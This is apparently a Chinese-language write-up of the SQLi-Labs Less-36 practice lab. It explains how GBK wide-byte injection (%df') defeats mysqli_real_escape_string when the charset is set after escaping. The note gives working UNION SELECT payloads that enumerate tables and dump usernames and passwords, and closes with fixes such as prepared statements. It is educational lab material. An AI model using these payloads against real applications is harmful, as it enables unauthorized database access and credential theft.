# SQLi-Labs Less-36 宽字节注入（mysqli_real_escape_string） 通关笔记

> L36 用了"更专业"的转义函数：`mysqli_real_escape_string`。
>
> **但只要字符集是 GBK，一样被绕过。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-36 (Bypass MySQL_real_escape_string) |
| 地址 | `http://localhost/sqli-labs/Less-36/` |
| 防护 | **`mysqli_real_escape_string` + `SET NAMES gbk`** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
function check_quotes($con1, $string){
    $string = mysqli_real_escape_string($con1, $string);
    return $string;
}

$id = check_quotes($con1, $_GET['id']);
mysqli_query($con1, "SET NAMES gbk");
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

**页面还会提示转义结果：**

```
Hint: The Query String you input is escaped as : 1\'
```

---

## 三、我的解题步骤

### 步骤 1：确认转义生效

```
?id=1'
```

**提示：`1\'`**

### 步骤 2：宽字节绕过

```
?id=-1%df' union select 1,0x41424344,3 -- 
```

**实测：**

```
Your Login name:ABCD
Your Password:3
```

### 步骤 3：爆库

```
?id=-1%df' union select 1,database(),3 -- 
```

**返回 `security`。**

### 步骤 4：爆表

```
?id=-1%df' union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

### 步骤 5：爆字段（用十六进制）

```
?id=-1%df' union select 1,group_concat(column_name),3
from information_schema.columns where table_name=0x7573657273 -- 
```

### 步骤 6：爆数据

```
?id=-1%df' union select 1,group_concat(username,0x3a,password),3 from users -- 
```

---

## 四、原理分析

### 4.1 `mysqli_real_escape_string` 比 `addslashes` 强在哪

| | `addslashes` | `mysqli_real_escape_string` |
| --- | --- | --- |
| 知道字符集吗 | ❌ 不知道 | ✅ 知道 |
| 转义 NUL | ✅ | ✅ |
| 转义 `%` `_` | ❌ | ✅ |

**理论上，它应该"知道连接字符集"并正确转义。**

**但这里有个致命顺序问题。**

### 4.2 顺序问题

```php
$id = mysqli_real_escape_string($con1, $_GET['id']);   // 先转义
mysqli_query($con1, "SET NAMES gbk");                  // 后设字符集
```

**转义的时候，连接还是默认字符集（latin1 或 utf8）。**

**转义完再切成 GBK → 之前转义的结果就被"重新解释"了。**

**正确的顺序应该是：先 `SET NAMES`，再 `real_escape_string`。**

### 4.3 转义之后发生了什么

```
输入：  0xDF 0x27
转义：  0xDF 0x5C 0x27
GBK：   0xDF5C = 運  +  0x27 = '
```

**反斜杠被当成汉字的后半个字节，引号重新生效。**

---

## 五、L32 / L33 / L36 三关对比

| | L32 | L33 | **L36** |
| --- | --- | --- | --- |
| 转义方式 | 手写函数 | `addslashes` | **`mysqli_real_escape_string`** |
| 字符集 | GBK | GBK | GBK |
| payload | `%df'` | `%df'` | `%df'` |
| 结果 | 一样 | 一样 | **一样** |

**三种转义，同一个漏洞。**

---

## 六、踩坑

### 坑 1：以为 "mysqli 版" 就安全

**不安全。问题在字符集，不在函数。**

### 坑 2：引号被转义

**爆字段用 `0x7573657273` 代替 `'users'`。**

### 坑 3：`%df` 写错位置

**必须紧挨着 `'`。**

---

## 七、防御

### 7.1 顺序对了才有效

```php
$link->set_charset('utf8mb4');        // 1. 先设字符集
$id = $link->real_escape_string($id); // 2. 再转义
```

### 7.2 根本解

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 防护 | `mysqli_real_escape_string` + GBK |
| 问题 | **先转义、后设字符集** |
| payload | `-1%df' union select ...` |
| 结果 | `security` + 全表 |

**一句话**：

> **转义函数再专业，字符集不对、顺序不对，一样白搭。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: mysqli_real_escape_string](https://www.php.net/manual/zh/mysqli.real-escape-string.php)
